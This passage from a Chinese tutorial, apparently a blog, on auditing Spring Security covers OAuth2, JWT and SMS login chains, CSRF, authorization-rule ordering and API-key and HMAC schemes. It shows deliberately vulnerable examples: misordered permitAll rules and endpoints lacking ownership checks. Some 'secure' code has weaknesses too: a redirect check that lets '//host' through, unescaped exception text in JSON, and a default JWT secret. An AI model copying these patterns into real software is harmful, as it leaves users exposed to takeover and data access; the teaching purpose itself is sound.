        return (request, response, accessDeniedException) -> {
            if (isAjaxRequest(request)) {
                response.setStatus(403);
                response.setContentType("application/json;charset=UTF-8");
                response.getWriter().write("{\"code\":403,\"message\":\"Forbidden\"}");
            } else {
                response.sendRedirect("/403");
            }
        };
    }

    private LogoutSuccessHandler logoutSuccessHandler() {
        return (request, response, authentication) -> {
            if (authentication != null) {
                log.info("User [{}] logged out", authentication.getName());
            }
            if (isAjaxRequest(request)) {
                response.setStatus(200);
                response.setContentType("application/json;charset=UTF-8");
                response.getWriter().write("{\"code\":200,\"message\":\"Logout success\"}");
            } else {
                response.sendRedirect("/login?logout");
            }
        };
    }

    private AuthenticationSuccessHandler rememberMeSuccessHandler() {
        // 可复用上面的 successHandler
        return authenticationSuccessHandler();
    }

    // 判断 Ajax 请求的辅助方法
    private boolean isAjaxRequest(HttpServletRequest request) {
        return "XMLHttpRequest".equals(request.getHeader("X-Requested-With"))
            || request.getHeader("Accept") != null
               && request.getHeader("Accept").contains("application/json");
    }

    private static final Logger log = LoggerFactory.getLogger(SecurityConfig.class);
}
```


**情景二：使用OAuth2登录**
首先是application.yaml的配置
```yaml
spring:
  security:
    oauth2:
      client:
        registration:
          google:
            client-id: ${GOOGLE_CLIENT_ID}
            client-secret: ${GOOGLE_CLIENT_SECRET}  # 绝不可明文硬编码
            scope: openid, profile, email
            # redirect-uri 使用模板，不要写死域名
            redirect-uri: "{baseScheme}://{baseHost}{basePort}/{basePath}/login/oauth2/code/{registrationId}"
        provider:
          google:
            # issuer-uri 由 Spring 自动推断
  session:
    store-type: redis           # 持久化会话到 Redis
    redis:
      flush-mode: on_save
      namespace: spring:session

server:
  forward-headers-strategy: framework   # 配合反向代理获取正确 Scheme

app:
  security:
    allowed-origins: https://your-frontend.com   # 前端域名
```
核心配置类
```java
@Configuration
@EnableWebSecurity
@EnableGlobalMethodSecurity(prePostEnabled = true) // 开启方法级权限
public class SecurityConfig {

    @Value("${app.security.allowed-origins}")
    private String allowedOrigins;

    // ----- 密码编码器（用于本地用户密码） -----
    @Bean
    public PasswordEncoder passwordEncoder() {
        return new BCryptPasswordEncoder();
    }

    // ----- OAuth2 用户信息服务（真正映射到本地数据库） -----
    @Bean
    public OAuth2UserService<OAuth2UserRequest, OAuth2User> oAuth2UserService(
            UserRepository userRepository,
            PasswordEncoder passwordEncoder) {
        DefaultOAuth2UserService delegate = new DefaultOAuth2UserService();

        return userRequest -> {
            // 1. 从第三方加载用户信息
            OAuth2User oauth2User = delegate.loadUser(userRequest);

            String registrationId = userRequest.getClientRegistration().getRegistrationId();
            String email = oauth2User.getAttribute("email");
            String name = oauth2User.getAttribute("name");

            // 2. 查找或创建本地用户
            User user = userRepository.findByEmail(email)
                .orElseGet(() -> createNewUser(userRequest, oauth2User, passwordEncoder));

            // 3. 检查用户是否被锁定
            if (user.isLocked()) {
                throw new LockedException("Account is locked");
            }

            // 4. 返回自定义的 OAuth2User（包含本地角色与权限）
            return new CustomOAuth2User(user, oauth2User.getAttributes());
        };
    }

    // ----- 核心安全过滤器链 -----
    @Bean
    public SecurityFilterChain securityFilterChain(HttpSecurity http,
                                                   OAuth2UserService<OAuth2UserRequest, OAuth2User> oAuth2UserService) throws Exception {
        http

            // ===== 1. 强制 HTTPS =====
            .requiresChannel(channel -> channel
                .anyRequest().requiresSecure()
            )

            // ===== 2. 安全响应头 =====
            .headers(headers -> headers
                .contentSecurityPolicy(csp -> csp
                    .policyDirectives("script-src 'self'"))
                .frameOptions().deny()
                .httpStrictTransportSecurity(hsts -> hsts
                    .includeSubDomains(true)
                    .maxAgeInSeconds(31536000))
                .contentTypeOptions()  // X-Content-Type-Options: nosniff
                .referrerPolicy(referrer -> referrer
                    .policy(ReferrerPolicy.SAME_ORIGIN))
                .permissionsPolicy(permissions -> permissions
                    .policy("geolocation=(), microphone=(), camera=()"))
            )

            // ===== 3. CORS（适配前后端分离） =====
            .cors(cors -> cors.configurationSource(corsConfigurationSource()))

            // ===== 4. CSRF 防护 =====
            .csrf(csrf -> csrf
                .csrfTokenRepository(CookieCsrfTokenRepository.withHttpOnlyFalse())
                // OAuth2 回调端点默认已受 state 保护，可忽略 CSRF token 校验
                .ignoringRequestMatchers("/login/oauth2/code/**")
            )

            // ===== 5. 会话管理（Redis 持久化） =====
            .sessionManagement(session -> session
                .sessionCreationPolicy(SessionCreationPolicy.IF_REQUIRED)
                .sessionFixation().migrateSession()  // 防护 session 固定攻击
                .maximumSessions(1)
                .maxSessionsPreventsLogin(true)
                .expiredUrl("/login?expired=true")
                .sessionRegistry(sessionRegistry())
            )

            // ===== 6. OAuth2 登录（增强） =====
            .oauth2Login(oauth2 -> oauth2
                .loginPage("/login")
                .defaultSuccessUrl("/dashboard", true)

                // ★ 防止开放重定向攻击：限制 success 后的跳转目标
                .successHandler(oAuth2AuthenticationSuccessHandler())

                .failureHandler(oAuth2AuthenticationFailureHandler())

                .userInfoEndpoint(userInfo -> userInfo
                    .userService(oAuth2UserService)
                )

                // ★ 可选的：限制 OAuth2 客户端注册 ID（防止未注册客户端）
                // .clientRegistrationRepository(...)
            )

            // ===== 7. 注销（含 OAuth2 token 撤销） =====
            .logout(logout -> logout
                .logoutUrl("/do-logout")
                .logoutSuccessHandler(oAuth2LogoutSuccessHandler())
                .invalidateHttpSession(true)
                .clearAuthentication(true)
                .deleteCookies("JSESSIONID", "XSRF-TOKEN")
            )

            // ===== 8. 授权规则 =====
            .authorizeHttpRequests(auth -> auth
                .requestMatchers("/", "/login", "/error", "/webjars/**").permitAll()
                .requestMatchers("/admin/**").hasRole("ADMIN")
                .anyRequest().authenticated()
            )

            // ===== 9. 异常处理 =====
            .exceptionHandling(ex -> ex
                .authenticationEntryPoint(oAuth2AuthenticationEntryPoint())
                .accessDeniedHandler(oAuth2AccessDeniedHandler())
            );

        return http.build();
    }

    // ========== 辅助 Bean ==========

    @Bean
    public SessionRegistry sessionRegistry() {
        return new SessionRegistryImpl();
    }

    @Bean
    public HttpSessionEventPublisher httpSessionEventPublisher() {
        return new HttpSessionEventPublisher();
    }

    // ========== 自定义 Handler ==========

    private AuthenticationSuccessHandler oAuth2AuthenticationSuccessHandler() {
        return (request, response, authentication) -> {
            // 审计日志
            log.info("OAuth2 login success: {} from provider {}",
                     authentication.getName(),
                     ((OAuth2AuthenticationToken) authentication).getAuthorizedClientRegistrationId());

            // 重置登录失败计数器（如果实现了）
            // loginAttemptService.loginSucceeded(authentication.getName());

            // 统一响应（Ajax / 页面）
            if (isAjaxRequest(request)) {
                response.setContentType("application/json;charset=UTF-8");
                response.getWriter().write("{\"code\":200,\"message\":\"login ok\"}");
                return;
            }
            // 安全跳转：只允许内部 URL，防止 open redirect
            String targetUrl = request.getParameter("redirect_uri");
            if (targetUrl != null && targetUrl.startsWith("/")) {
                response.sendRedirect(targetUrl);
            } else {
                response.sendRedirect("/dashboard");
            }
        };
    }

    private AuthenticationFailureHandler oAuth2AuthenticationFailureHandler() {
        return (request, response, exception) -> {
            log.warn("OAuth2 login failed: {} - {}", exception.getClass().getSimpleName(), exception.getMessage());

            if (isAjaxRequest(request)) {
                response.setStatus(401);
                response.setContentType("application/json;charset=UTF-8");
                response.getWriter().write("{\"code\":401,\"message\":\"" + exception.getMessage() + "\"}");
                return;
            }
            response.sendRedirect("/login?error=" + exception.getClass().getSimpleName());
        };
    }

    private LogoutSuccessHandler oAuth2LogoutSuccessHandler() {
        return (request, response, authentication) -> {
            if (authentication != null) {
                // 审计日志
                log.info("User {} logged out", authentication.getName());

                // 如果有 OAuth2 token，可调用 provider 撤销端点（可选）
                // revokedTokenService.revoke(authentication);
            }

            if (isAjaxRequest(request)) {
                response.setContentType("application/json;charset=UTF-8");
                response.getWriter().write("{\"code\":200,\"message\":\"logged out\"}");
                return;
            }
            response.sendRedirect("/login?logout");
        };
    }

    private AuthenticationEntryPoint oAuth2AuthenticationEntryPoint() {
        return (request, response, authException) -> {
            // 让 OAuth2 自动重定向到 provider 登录页面
            // 对于 Ajax 请求，返回 401
            if (isAjaxRequest(request)) {
                response.setStatus(401);
                response.setContentType("application/json;charset=UTF-8");
                response.getWriter().write("{\"code\":401,\"message\":\"not authenticated\"}");
                return;
            }
            // 默认 Spring Security OAuth2 会处理重定向，此处保持默认
            // 但如果是自定义登录页，可 redirect
            response.sendRedirect("/login");
        };
    }

    private AccessDeniedHandler oAuth2AccessDeniedHandler() {
        return (request, response, accessDeniedException) -> {
            if (isAjaxRequest(request)) {
                response.setStatus(403);
                response.setContentType("application/json;charset=UTF-8");
                response.getWriter().write("{\"code\":403,\"message\":\"access denied\"}");
                return;
            }
            response.sendRedirect("/403");
        };
    }

    // ----- CORS 配置 -----
    private CorsConfigurationSource corsConfigurationSource() {
        CorsConfiguration config = new CorsConfiguration();
        config.setAllowedOrigins(List.of(allowedOrigins));  // 明确写出前端域名
        config.setAllowedMethods(Arrays.asList("GET", "POST", "PUT", "DELETE", "OPTIONS"));
        config.setAllowedHeaders(List.of("*"));
        config.setAllowCredentials(true);
        config.setMaxAge(3600L);

        UrlBasedCorsConfigurationSource source = new UrlBasedCorsConfigurationSource();
        source.registerCorsConfiguration("/**", config);
        return source;
    }

    // ----- 辅助方法 -----
    private boolean isAjaxRequest(HttpServletRequest request) {
        return "XMLHttpRequest".equals(request.getHeader("X-Requested-With"))
            || (request.getHeader("Accept") != null
                && request.getHeader("Accept").contains("application/json"));
    }

    private static final Logger log = LoggerFactory.getLogger(SecurityConfig.class);
}
```

**情景三：表单+JWT登录**
```yaml
app:
  jwt:
    secret: ${JWT_SECRET:changeMeInProdToAStrongSecret}   # 至少 256 位密钥，生产用环境变量
    expiration-ms: 3600000                                 # 1 小时
  security:
    allowed-origins: https://your-frontend.com             # 前端域名

spring:
  datasource:
    url: jdbc:mysql://localhost:3306/db?useSSL=true
    username: ${DB_USER}
    password: ${DB_PASS}

server:
  forward-headers-strategy: framework
  ssl:
    enabled: true   # 生产必须开启 HTTPS
```
核心配置类
```java
@Bean
public SecurityFilterChain securityFilterChain(HttpSecurity http,
                                               JwtTokenProvider jwtTokenProvider) throws Exception {
    http
        .requiresChannel(channel -> channel.anyRequest().requiresSecure())
        .headers(headers -> headers
            .frameOptions().deny()
            .httpStrictTransportSecurity(hsts -> hsts.includeSubDomains(true).maxAgeInSeconds(31536000))
            .contentSecurityPolicy("script-src 'self'")
            .contentTypeOptions()
        )
        .cors(cors -> cors.configurationSource(corsConfigurationSource()))
        .csrf(csrf -> csrf.disable())                 // 无状态 JWT 不需要 CSRF
        .sessionManagement(session -> session.sessionCreationPolicy(SessionCreationPolicy.STATELESS))

        // ★ 使用默认的表单登录过滤器
        .formLogin(form -> form
            .loginProcessingUrl("/api/auth/login")       // 登录端点
            .successHandler(new AuthenticationSuccessHandler() {
                @Override
                public void onAuthenticationSuccess(HttpServletRequest request,
                                                    HttpServletResponse response,
                                                    Authentication authentication) throws IOException {
                    // 1. 生成 JWT
                    String token = jwtTokenProvider.generateToken(authentication);
                    // 2. 设置响应头
                    response.setHeader("Authorization", "Bearer " + token);
                    // 3. 返回 JSON
                    response.setContentType("application/json;charset=UTF-8");
                    response.getWriter().write("{\"token\":\"" + token + "\"}");
                }
            })
            .failureHandler(new AuthenticationFailureHandler() {
                @Override
                public void onAuthenticationFailure(HttpServletRequest request,
                                                    HttpServletResponse response,
                                                    AuthenticationException exception) throws IOException {
                    response.setStatus(401);
                    response.setContentType("application/json;charset=UTF-8");
                    response.getWriter().write("{\"error\":\"Bad credentials\"}");
                }
            })
            .permitAll()
        )

        .authorizeHttpRequests(auth -> auth
            .requestMatchers("/api/auth/**").permitAll()
            .requestMatchers("/admin/**").hasRole("ADMIN")
            .anyRequest().authenticated()
        )

        .exceptionHandling(ex -> ex
            .authenticationEntryPoint((request, response, authException) -> {
                response.setStatus(401);
                response.setContentType("application/json;charset=UTF-8");
                response.getWriter().write("{\"error\":\"Unauthorized\"}");
            })
            .accessDeniedHandler((request, response, accessDeniedException) -> {
                response.setStatus(403);
                response.setContentType("application/json;charset=UTF-8");
                response.getWriter().write("{\"error\":\"Forbidden\"}");
            })
        )

        // ★ JWT 鉴权过滤器仍需保留（用于后续请求校验 Token）
        .addFilterAfter(new JwtTokenAuthenticationFilter(jwtTokenProvider, userDetailsService),
                        UsernamePasswordAuthenticationFilter.class);

    return http.build();
}
```
JWT鉴权过滤器
```java
public class JwtTokenAuthenticationFilter extends OncePerRequestFilter {

    private final JwtTokenProvider jwtTokenProvider;
    private final UserDetailsService userDetailsService;

    public JwtTokenAuthenticationFilter(JwtTokenProvider jwtTokenProvider,
                                        UserDetailsService userDetailsService) {
        this.jwtTokenProvider = jwtTokenProvider;
        this.userDetailsService = userDetailsService;
    }

    @Override
    protected void doFilterInternal(HttpServletRequest request,
                                    HttpServletResponse response,
                                    FilterChain filterChain)
            throws ServletException, IOException {
        String token = resolveToken(request);

        if (token != null && jwtTokenProvider.validateToken(token)) {
            String username = jwtTokenProvider.getUsernameFromToken(token);
            UserDetails userDetails = userDetailsService.loadUserByUsername(username);
            UsernamePasswordAuthenticationToken authentication =
                    new UsernamePasswordAuthenticationToken(userDetails, null, userDetails.getAuthorities());
            authentication.setDetails(new WebAuthenticationDetailsSource().buildDetails(request));
            SecurityContextHolder.getContext().setAuthentication(authentication);
        }
        filterChain.doFilter(request, response);
    }

    private String resolveToken(HttpServletRequest request) {
        String bearerToken = request.getHeader("Authorization");
        if (bearerToken != null && bearerToken.startsWith("Bearer ")) {
            return bearerToken.substring(7);
        }
        return null;
    }
}
```


在接下来的场景之中，我们就不再提供全量的代码了，注意关注不同登录场景之下，SecurityFilterChain是怎么组织的。

**情景四：更复合一点的例子，表单+短信验证码+OAuth2**

```java
@Configuration
@EnableWebSecurity
public class SecurityConfig {

    @Bean
    public SecurityFilterChain filterChain(HttpSecurity http) throws Exception {
        http
            // 1. 基础安全设置（所有认证方式共享）
            .requiresChannel(channel -> channel.anyRequest().requiresSecure())
            .headers(headers -> headers.frameOptions().deny().httpStrictTransportSecurity(...))
            .cors(...)
            .csrf(csrf -> csrf.disable())  // 无状态或使用 JWT 时可置 disable
            .sessionManagement(session -> session.sessionCreationPolicy(SessionCreationPolicy.STATELESS))
            .exceptionHandling(ex -> ex.authenticationEntryPoint(...).accessDeniedHandler(...))

            // 2. 授权规则（所有路径统一放行）
            .authorizeHttpRequests(auth -> auth
                .requestMatchers("/api/login/**", "/login/**", "/webjars/**").permitAll()
                .anyRequest().authenticated()
            )

            // ----- 3. 表单登录 -----
            .formLogin(form -> form
                .loginProcessingUrl("/api/login/form")   // 指定表单提交端点
                .successHandler(jwtSuccessHandler())      // 返回 JWT
                .failureHandler(jsonFailureHandler())
                .permitAll()
            )

            // ----- 4. OAuth2 登录 -----
            .oauth2Login(oauth2 -> oauth2
                .loginPage("/api/login/oauth2")           // 可选：自定义跳转页面
                .authorizationEndpoint(auth -> auth
                    .baseUri("/api/login/oauth2/authorize"))  // 发起 OAuth2 授权请求的端点
                .redirectionEndpoint(redir -> redir
                    .baseUri("/api/login/oauth2/callback/*")) // 回调端点
                .successHandler(jwtSuccessHandler())
                .failureHandler(jsonFailureHandler())
                .userInfoEndpoint(userInfo -> userInfo
                    .userService(customOAuth2UserService()))
            )

            // ----- 5. 短信验证码登录（自定义过滤器） -----
            .addFilterBefore(smsAuthenticationFilter(), UsernamePasswordAuthenticationFilter.class);
            // 注意：将 SMS 过滤器放在表单过滤器之前，避免路径混淆

        return http.build();
    }

    // 自定义短信验证码过滤器（只处理 POST /api/login/sms）
    private SmsAuthenticationFilter smsAuthenticationFilter() {
        SmsAuthenticationFilter filter = new SmsAuthenticationFilter();
        filter.setFilterProcessesUrl("/api/login/sms");  // 只处理该路径
        filter.setAuthenticationSuccessHandler(jwtSuccessHandler());
        filter.setAuthenticationFailureHandler(jsonFailureHandler());
        return filter;
    }

    // 自定义短信 Provider（与 SmsAuthenticationFilter 配合）
    @Bean
    public SmsAuthenticationProvider smsAuthenticationProvider() {
        return new SmsAuthenticationProvider(smsService());
    }
}
```
这个过滤链顺序如下：
```java
SecurityContextPersistenceFilter
  → SmsAuthenticationFilter            (addFilterBefore UsernamePasswordAuthenticationFilter)
      → UsernamePasswordAuthenticationFilter    (处理表单登录)
          → OAuth2LoginAuthenticationFilter     (处理 OAuth2 回调)
              → ExceptionTranslationFilter
                  → FilterSecurityInterceptor
```
比如一个需要短信验证的请求到这里来了，故事是这样的：
```
请请求 POST /api/login/sms
   ↓
SecurityContextHolderFilter —— 恢复 SecurityContext（可能为空）
   ↓
SmsAuthenticationFilter —— 匹配路径，执行短信认证
   ↓（认证成功，设置 SecurityContext）
UsernamePasswordAuthenticationFilter —— 路径不匹配，跳过
   ↓
OAuth2LoginAuthenticationFilter —— 路径不匹配，跳过
   ↓
ExceptionTranslationFilter —— 没有异常，跳过
   ↓
FilterSecurityInterceptor —— 检查授权（SecurityContext 已有用户，放行）
```

#### 再讨论常见的一些安全问题

1. authorizeHttpRequests的顺序

authorizeHttpRequests() 中的规则必须按“从最严格到最宽松”的顺序书写。

因为Spring Security 会从上到下依次匹配，❗**一旦某条规则匹配，就执行该规则对应的权限要求，后续规则不再生效**。如果顺序不当，严格规则会被宽松规则“覆盖”，导致预期外的越权。

```java
.authorizeHttpRequests(auth -> auth
    .requestMatchers("/admin/**").hasRole("ADMIN")   // 规则 1
    .requestMatchers("/home/**").hasAnyRole("USER","ADMIN") //规则2
    .requestMatchers("/public/**", "/login", "/error").permitAll() // 规则 3
    .anyRequest().authenticated()                    // 规则 4（兜底）
)
```

比如像这样错的就很夸张了，当然通常也没有人这样写。审计的时候，可能关注一些不同规则和路径顺序的合理性，然后在有测试账号的时候，关注一下测试账号权限放的位置是否合理。
```java
.authorizeHttpRequests(auth -> auth
    .requestMatchers("/**").permitAll()               // 规则 1：通配所有路径
    .requestMatchers("/admin/**").hasRole("ADMIN")    // 规则 2：永远不会执行
    .anyRequest().authenticated()                     // 规则 3：同样不会执行
)
```

再像这样，也不太合适。可能在刚开始使用的时候，看起来没有什么问题。但是如果后面添加了新的接口，这个接口会是默认公开的。如果此时，开发者只记得加接口，忘记加规则。或者更糟糕一点，之前写配置的人此时已经不在原来的项目组，交接的时候，这里可能只是一个“小问题”，至少不是天天要看的业务问题，那就灾难性了。
```java
.authorizeHttpRequests(auth -> auth
    .requestMatchers("/admin/**").hasRole("ADMIN")
    .anyRequest().permitAll()            // 所有其他路径都公开
)
```

2. 多个 SecurityFilterChain 的 securityMatcher 重叠导致绕过
```java
@Configuration
@Order(1)  // 优先级高（值越小越优先）
public class LowSecurityChain {
    @Bean
    public SecurityFilterChain lowChain(HttpSecurity http) throws Exception {
        http.securityMatcher("/api/public/**")
            .authorizeHttpRequests(auth -> auth.anyRequest().permitAll());  // 完全公开
        return http.build();
    }
}

@Configuration
@Order(2)
public class HighSecurityChain {
    @Bean
    public SecurityFilterChain highChain(HttpSecurity http) throws Exception {
        http.securityMatcher("/api/**")  // 注意：/api/public/** 也匹配这个模式
            .authorizeHttpRequests(auth -> auth.anyRequest().authenticated());
        return http.build();
    }
}
```
这里因为 @Order(1) 的链先被检查，/api/public/some 请求先匹配 LowSecurityChain（.securityMatcher("/api/public/**") 匹配），从而被放行，不会走到高安全链。其实和我们讨论的第一种问题具有相似性。

3. 配置里面的csrf是干什么用的？

这个地方体现出spring security比shiro好的一点，spring security是提供内置的`csrf token`的。所以，聪明的你发现，下面这段代码，就是生成一个`csrf token`，存在一个前端 JS 可读的 Cookie 里面，然后由前端读取后放入请求头，这属于常见的 Cookie + Header CSRF 防护方案。

>因此，这里必须设置 HttpOnly=false，因为前端 JavaScript 需要读取这个 Cookie，并把 token 放到请求头中；如果是 HttpOnly=true，JS 将无法读取。审计的时候，不要看到这个地方HttpOnly=false就觉得有问题。

许多教学项目里面，这个地方是被`disable`的，那是因为那些前后端分离，且只教后端的项目，有些时候是没有前端代码的，而这种`csrf token`的校验是需要前端JS配置的。如果不关的话，用postman等端口测试工具测试，会通过不了校验的。但在生产环境下，这里还是要写出来的。


```java
            .csrf(csrf -> csrf
                .csrfTokenRepository(CookieCsrfTokenRepository.withHttpOnlyFalse()) // JS 可读
                .csrfTokenRequestHandler(new CsrfTokenRequestAttributeHandler())     // 将 CSRF Token 暴露到请求属性默认从请求头读取
                .ignoringRequestMatchers("/api/public/**") // 公开 API 可忽略
            )
```
究竟需不需要`csrf token`这个东西，大概是如下表所示的
| 认证方式                         | 是否有 Cookie 传递凭证        | 建议 CSRF  | 理由                     |
| ---------------------------- | ---------------------- | -------- | ---------------------- |
| Session + Cookie（传统表单登录）     | 是                      | **必须开启** | 浏览器自动携带 Cookie，易受 CSRF |
| Session + Cookie（SPA 前端）     | 是（`JSESSIONID` cookie） | **必须开启** | 同上                     |
| JWT 存储在 Cookie 中（`httpOnly`） | 是                      | **必须开启** | Cookie 仍是凭证载体          |
| JWT 存储在 `Authorization` 头部   | 否                      | 可以关闭     | 浏览器不会自动附加              |
| OAuth2 使用 Cookie 存储 Session  | 是                      | **必须开启** | 凭证通过 Cookie 传递         |
| OAuth2 使用 `Bearer Token` 头   | 否                      | 可以关闭     | 无 Cookie 凭证            |
| API 认证（API Key、HMAC）         | 否                      | 可以关闭     | 无 Cookie 凭证            |

但其实你发现，我们之前讨论过的一点是，现在其实更喜欢把维持登录状态的`token`放在HTTPONLY的cookie里面，因为放在localStorage里面，会有XSS风险。而XSS的严重程度，是比CSRF高很多的。
那么通常来说，还是要开启csrf防护的，然后只对少数你不需要且符合安全要求的接口，或者那种开了csrf防护会登不上去的接口，像这样做`.ignoringRequestMatchers("")`，这是更合理的。

补充一点是，其实防范CSRF的机制很多，比如浏览器层面的SameSite机制，Origin / Referer……不能因为已经有了比如说SameSite机制，就不适用`csrf token`，这个需要多重防护叠加。比较标准的实践是
```
Cookie 凭证 + CSRF Token + SameSite + 必要时来源校验 + 敏感操作二次验证或者二级密码
```

然后，实际情况下，不同新旧程度的项目，可能使用的认证方案不太一样，我们在做审计的时候，要根据项目之中使用的具体机制，看是否符合安全要求。毕竟，也不是说所有的项目都是处于最佳安全实践的状态下的。



### 3.9 接口鉴权


之所以讨论这个话题，是因为最近看到一些JD中还是对接口鉴权是有需求的。

当我刚开始看到接口鉴权的时候，我在想这个东西一定很高大上，嗯，鉴权，说不定还和什么密码学，零信任模型有关系，说不定还需要什么研究经历什么论文才能够上。

不过好在，实际上没有那么复杂。接口鉴权其实回答两个问题，一是，你是谁，二是，你有没有权限访问这个接口，这个资源，这个操作。也就是我们通常所说的授权。

更通俗一点是。小明同学登录了A网站，输入密码/扫码/短信验证，总之登录成功之后，我们证明了一件事，就是小明同学确实是合法用户，这个就是认证。

然后小明同学开始查看自己的订单，自己查询自己的订单这个肯定是可以的，但是如果小明同学去查小红同学的订单，这个就不太合理了，就不应该同意了。这个就叫做授权。

比如典型的接口鉴权失效，或者说没有进行合理的鉴权例子如下。只要提供一个合法地id，我们可以更新任何文章或者删除任何文章，不管它们是否属于我们。
```java
//controller层
@PutMapping
public Result<String> update(@RequestBody @Validated(Article.Update.class) Article article) {
    articleService.update(article);
    return Result.success();
}

@DeleteMapping
public Result<String> delete(@NotNull final Integer id) {
    articleService.delete(id);
    return Result.success();
}
//service层
@Override
public void update(final Article article) {
articleMapper.update(article);
}

@Override
public void delete(final Integer id) {
articleMapper.delete(id);
}
```

那么常见的接口鉴权方案有哪些呢？

首先是做身份认证，这个我们在上面讨论过身份验证的方案比如：
- JWT/Bearer Token
- Session + Cookie
- OAuth2
- HMAC
- mTLS

然后需要讨论的一个问题是，什么人有资格访问什么，使用什么接口。这个就是权限模型方面的问题。
比如，你可以基于RBAC，基于ABAC。

但是，这在一些时候，其实并不太够。


#### 3.9.1 基础情况

**用户登录后调用接口场景**：常规的web场景下

比如小明同学是用户，用户的权限是可以访问订单。听起来好像没有问题。但就像我们上面说的，其实小明只能够访问他自己的订单才对。

因此这个地方其实应该还有要有一个对象级别的鉴权，方法级别的有些时候都还有点不够。

怎么做对象级别的鉴权呢？

这个东西就很简单了。核心思想就是，去数据库查询一下，看这个订单是否真的属于小明同学。

实现上，最常见的就是

```java
public OrderDTO getOrderDetail(Long orderId, Long currentUserId) {
    Order order = orderRepository.findById(orderId)
        .orElseThrow(() -> new NotFoundException("订单不存在"));

    if (!order.getUserId().equals(currentUserId)) {
        throw new ForbiddenException("无权访问该订单");
    }

    return OrderDTO.from(order);
}
```
或者直接这样查也行
```java
public OrderDTO getOrderDetail(Long orderId, Long currentUserId) {
    Order order = orderRepository.findByIdAndUserId(orderId, currentUserId)
        .orElseThrow(() -> new ForbiddenException("订单不存在或无权访问"));

    return OrderDTO.from(order);
}
```
也可以使用AOP或者注解来做。
不过这种除非你有大规模的类似规则，否则不建议。一方面太隐式了，不好管理。另一方面，调式成本很高，复杂业务容易绕晕。

然后spring security也提供了一些优雅的用法
```java
@PreAuthorize("@orderPermissionChecker.canView(#orderId, authentication)")
public OrderDTO getOrder(@PathVariable Long orderId) {
    return orderService.getOrder(orderId);
}
```
然后再写一个Bean
```java
@Component
public class OrderPermissionChecker {

    @Autowired
    private OrderRepository orderRepository;

    public boolean canView(Long orderId, Authentication authentication) {
        CustomUserPrincipal principal = (CustomUserPrincipal) authentication.getPrincipal();

        if (principal.hasRole("ADMIN")) {
            return true;
        }

        return orderRepository.existsByIdAndUserId(orderId, principal.getUserId());
    }
}
```
缺点就在于，会变得难读。考虑到一些自动化审计的场景，这个可能会卡自动化审计。对象级的校验，我感觉还是放在业务层比较好，代码直观，也给code review省事。

上面大概就是用户登录后调用接口的场景下，接口鉴权大概在做的事情。比如一个典型的过程就是：
```
用户登录，验证账号密码->
服务端签发 access token->
客户端调用接口时带上 Bearer token->
网关或服务端校验 token->
解析用户身份和角色->
执行权限判断->
返回数据
```

**那开放平台第三方调用呢？**

这个时候我们就要说到API Key这个东西。

比如现有一个接口
```http
GET /api/weather?city=shanghai
```
但是我只想提供给我的用户使用，那么这个时候，我给对方一个凭证(api key)，对方在调用这个接口的时候，在Header里面带上这个key（不要带在查询参数里面，容易被日志，浏览器历史，或者代理，监控，中间件等记录下来）。我拿到请求之后，把这个key拿出来，和数据库里面对照一下，看是不是合法的key，是不是对应weather这个应用，有没有过期……都通过后允许使用这个接口。

那么像这样的东西，有一个要求就是，最好不要那么容易被伪造，被窃取。不然，A网站提供的API key都长这个样`A-key-XXXXX`，那我就可以提供猜测或者遍历的方式去推测合法的key，不付钱地去使用A网站提供的服务。

再比如一个并不算API Key，但是逻辑上很贴切的案例：比如某车企，现在

因此通常来说API Key要是一个高随机的字符串比如`sk_8Jf93kLmQa72Zx...`。

简单的流程比如像这个样子
```java
public class ApiKeyAuthFilter extends OncePerRequestFilter {

    private final ApiKeyService apiKeyService;

    public ApiKeyAuthFilter(ApiKeyService apiKeyService) {
        this.apiKeyService = apiKeyService;
    }

    @Override
    protected void doFilterInternal(HttpServletRequest request,
                                    HttpServletResponse response,
                                    FilterChain filterChain)
            throws ServletException, IOException {

        String apiKey = request.getHeader("X-API-Key");
        if (apiKey == null || apiKey.isBlank()) {
            response.setStatus(HttpServletResponse.SC_UNAUTHORIZED);
            response.getWriter().write("Missing API Key");
            return;
        }

        ApiClient client = apiKeyService.validate(apiKey);
        if (client == null) {
            response.setStatus(HttpServletResponse.SC_UNAUTHORIZED);
            response.getWriter().write("Invalid API Key");
            return;
        }

        request.setAttribute("apiClient", client);
        filterChain.doFilter(request, response);
    }
}
```
```java
@Service
public class ApiKeyService {

    @Autowired
    private ApiClientRepository repository;

    public ApiClient validate(String apiKey) {
        ApiClient client = repository.findByApiKey(apiKey);
        if (client == null) {
            return null;
        }
        if (!client.isEnabled()) {
            return null;
        }
        if (client.getExpireTime() != null && client.getExpireTime().isBefore(LocalDateTime.now())) {
            return null;
        }
        return client;
    }
}
```

但其实我们发现，这个地方有一个问题，就是api key很多时候，它是长期不变的。在上面的验证之中，很明显的是，我们只验证了api key合法性，但是没有验证api key的归属。比如是不是购买这个api key用户正在使用它？

产生的风险就会是，这种api key就像一张没有密码也不记名的公交卡，谁拿到了，都能够刷它做地铁。然后在一些服务使用方，编码不规范的情况下，还容易把这个key给硬编码。

总的来说，单独使用api key安全性十分有限，只适用于一些对于安全要求比较低的场景。


❓ 对于一些开放的第三方平台现在是怎么做的呢？

一些典型的实践是
```
API Key + Secret + HMAC
```

>HMAC 可以理解成一种基于共享密钥的消息认证方式，常用来对请求做签名，保证请求没有被篡改。进一步理解就是，HMAC是JWT可以选择的一种实现算法。

这个实践我们需要分两种情况讨论：

1. secret只负责签名

即，API接口提供方保存一个secret，当给用户颁发`api key`时，这样`signature = HMAC(secret, method + path + body + timestamp + nonce)`，实际上颁发的是一个签名。

如果只是平台自己持有`secret`，而用户手里只有一个`api key`，那么服务端本质上只能校验这个`key`是否是自己签发的、是否还有效，而不能据此证明这次请求一定是`api key`的合法持有者本人发起的。


这样做绝对安全嘛？能不能防我们上面所的问题？

——能够防一部分，但是并不是全部。

首先，我们来看签名的好处在于什么，主要是防篡改，防伪造。于是在你的`secret`合乎安全规范时，至少解决了一个问题，那就是，我想去通过猜测/遍历的方式去伪造一个合法的`api key`，not so easy，资源被盗用的风险降低了。

>这个和早期的一些软件被盗用也是具有一定的相似之处，假设这个签名算法不够安全，或者`secret`不符合安全规范，比如直接打包到本地的软件里面，虽说加壳了，但也有可能被逆向出来或者hook出来，这样就可以利用`secret`去伪造一个合法的`api key`了。所以，理论来说，`secret`还是不要离开后端服务器比较好。

但，你发现没有有什么问题不能够解决呢？比如像我们的钞票，其实防伪防篡改做的很好，但是不妨碍，我在地上捡个钱，或者去偷个钱，然后把它用出去。也就是说还是没有身份上的绑定。

